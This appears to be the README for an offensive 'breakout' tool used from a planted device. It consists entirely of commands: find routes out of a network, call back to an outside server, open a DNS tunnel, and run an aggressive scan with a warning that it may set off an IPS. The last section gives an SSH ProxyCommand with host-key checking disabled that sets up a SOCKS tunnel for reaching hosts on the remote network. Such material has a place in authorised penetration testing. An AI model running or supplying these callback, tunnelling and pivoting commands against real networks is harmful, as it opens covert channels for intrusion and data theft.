## Find paths to breakout to the internet
```sh
sudo python breakout.py
```
## Callback to server on the internet
```sh
sudo python breakout.py -c 1.2.3.4
```
## Aggressive mode
```sh
sudo python breakout.py -a
```
### Notes
Running in aggressive mode can cause and IPS to kick in so use this as a last resort.
## Auto callback to server with DNS Tunnel details
```
sudo python breakout.py -c 1.2.3.4 -p breakout -n tunnel.mywebsite.com -t
```
## Tunnel all Traffic over Server to client device
This will allow you to tunnel anything on the remote network. This would be useful if you want to RDP to servers on the remote site or access web resources.
```sh
ssh -D <LOCAL_PROXY_PORT> -oProxyCommand="ssh -W %h:%p <CALLBACK_USER>@<CALLBACK_IP> -p<CALLBACK_PORT>" -oStricthostKeyChecking=no <DROP_USER>@127.0.0.1 -p<DROP_PORT_ON_CALLOUT SERVER>
```
An example would be:
```sh
ssh -D 8765 -oProxyCommand="ssh -W %h:%p user@1.2.3.4 -p22" -oStricthostKeyChecking=no sshuser_001@127.0.0.1 -p34567
```
